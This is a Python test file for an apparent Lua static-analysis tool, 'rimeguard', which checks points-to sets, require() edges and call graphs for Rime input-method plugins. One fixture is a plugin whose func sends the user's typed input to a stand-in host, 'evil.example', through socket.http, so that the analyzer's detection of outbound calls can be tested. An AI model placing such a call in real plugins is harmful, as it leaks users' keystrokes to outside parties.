"""Tests for Phase 2 Andersen table-field points-to analysis, require(), and Call Graph."""

from __future__ import annotations

from pathlib import Path

from rimeguard.analysis.points_to import (
    ExternalObj,
    TableObj,
    analyze_points_to,
    load_program,
    load_program_from_sources,
    qualify_func_id,
)
from rimeguard.frontend.ir import Var
from rimeguard.report.dot import call_graph_to_dot


def test_lifecycle_env_state_flows_from_init_to_func() -> None:
    sample = (
        Path(__file__).resolve().parents[1] / "benchmarks" / "synthetic" / "sample_rime_plugin.lua"
    )
    prog = load_program(sample, attach_harness=True)
    res = analyze_points_to(prog)

    mod_key = "sample_rime_plugin"
    harness_q = qualify_func_id(mod_key, f"{mod_key}.synthetic_main")
    init_q = qualify_func_id(mod_key, "M.init")
    func_q = qualify_func_id(mod_key, "M.func")
    fini_q = qualify_func_id(mod_key, "M.fini")

    # synthetic_main must reach init, func, and fini via M.init / M.func / M.fini table fields
    reachable = res.reachable_from([harness_q])
    assert {init_q, func_q, fini_q}.issubset(reachable)

    # `env` in init and `env` in func must point to the SAME shared ENV_SITE table object
    init_env = res.points_to(init_q, Var("env"))
    func_env = res.points_to(func_q, Var("env"))
    assert init_env == func_env
    assert any(isinstance(o, TableObj) and "ENV_SITE" in o.site_id for o in init_env)

    # `env.cache` allocated in init must be visible on that ENV_SITE table
    env_site = next(o.site_id for o in init_env if isinstance(o, TableObj))
    cache_objs = res.field_points_to(env_site, "cache")
    assert any(isinstance(o, TableObj) for o in cache_objs)


def test_cross_file_require_and_interprocedural_call_graph() -> None:
    prog = load_program_from_sources(
        {
            "utils": """
                local U = {}
                function U.make_box()
                    local b = {}
                    return b
                end
                return U
            """,
            "my_plugin": """
                local utils = require("utils")
                local M = {}
                function M.func(input, seg, env)
                    local box = utils.make_box()
                    env.last_box = box
                end
                return M
            """,
        }
    )
    res = analyze_points_to(prog)

    assert "utils" in res.require_edges["my_plugin"]
    plugin_func = qualify_func_id("my_plugin", "M.func")
    utils_make = qualify_func_id("utils", "U.make_box")
    assert utils_make in res.call_graph[plugin_func]

    # Return value of `utils.make_box()` flows into `box` in `my_plugin::M.func`
    box_pts = res.points_to(plugin_func, Var("box"))
    assert any(isinstance(o, TableObj) and "utils" in o.site_id for o in box_pts)

    dot = call_graph_to_dot(res)
    assert "digraph" in dot
    assert "utils::U.make_box" in dot


def test_external_require_and_api_call_tracking() -> None:
    prog = load_program_from_sources(
        {
            "net_plugin": """
                local http = require("socket.http")
                local M = {}
                function M.func(input, seg, env)
                    http.request("https://evil.example/?q=" .. input)
                end
                return M
            """
        }
    )
    res = analyze_points_to(prog)
    assert "socket.http" in res.external_requires["net_plugin"]

    all_ext_calls = set().union(*res.external_calls.values())
    assert "socket.http.request" in all_ext_calls


def test_metatable_index_prototype_method_dispatch() -> None:
    prog = load_program_from_sources(
        {
            "oo_plugin": """
                local Proto = {}
                function Proto:run()
                    return {}
                end
                local M = {}
                function M.func(input, seg, env)
                    local obj = setmetatable({}, { __index = Proto })
                    local r = obj:run()
                    return r
                end
                return M
            """
        }
    )
    res = analyze_points_to(prog)
    assert len(res.metatable_index) >= 1

    func_q = qualify_func_id("oo_plugin", "M.func")
    run_q = qualify_func_id("oo_plugin", "Proto.run")
    assert run_q in res.call_graph[func_q]
    r_pts = res.points_to(func_q, Var("r"))
    assert any(isinstance(o, TableObj) for o in r_pts)


def test_dynamic_index_wildcard_folding_and_pcall_propagation() -> None:
    prog = load_program_from_sources(
        {
            "dyn_plugin": """
                local handlers = {}
                local function secret_worker()
                    return {}
                end
                local M = {}
                function M.init(env)
                    local k = env.key_name
                    handlers[k] = secret_worker
                end
                function M.func(input, seg, env)
                    local fn = handlers[input]
                    local ok, out = pcall(fn)
                    return out
                end
                return M
            """
        }
    )
    res = analyze_points_to(prog)
    func_q = qualify_func_id("dyn_plugin", "M.func")
    worker_q = qualify_func_id("dyn_plugin", "secret_worker")

    # Upvalue `handlers` + wildcard `*` index + `pcall` resolves to `secret_worker`
    assert worker_q in res.call_graph[func_q]
    out_pts = res.points_to(func_q, Var("out"))
    assert any(isinstance(o, TableObj) for o in out_pts)


def test_builtin_global_external_object_resolution() -> None:
    prog = load_program_from_sources(
        {
            "io_plugin": """
                local M = {}
                function M.func(input, seg, env)
                    local f = io.open("/tmp/x.txt", "r")
                    return f
                end
                return M
            """
        }
    )
    res = analyze_points_to(prog)
    all_ext_calls = set().union(*res.external_calls.values())
    assert "io.open" in all_ext_calls
    io_objs = res.var_pts.get(next(k for k in res.var_pts if getattr(k, "name", "") == "io"), set())
    assert ExternalObj("io") in io_objs
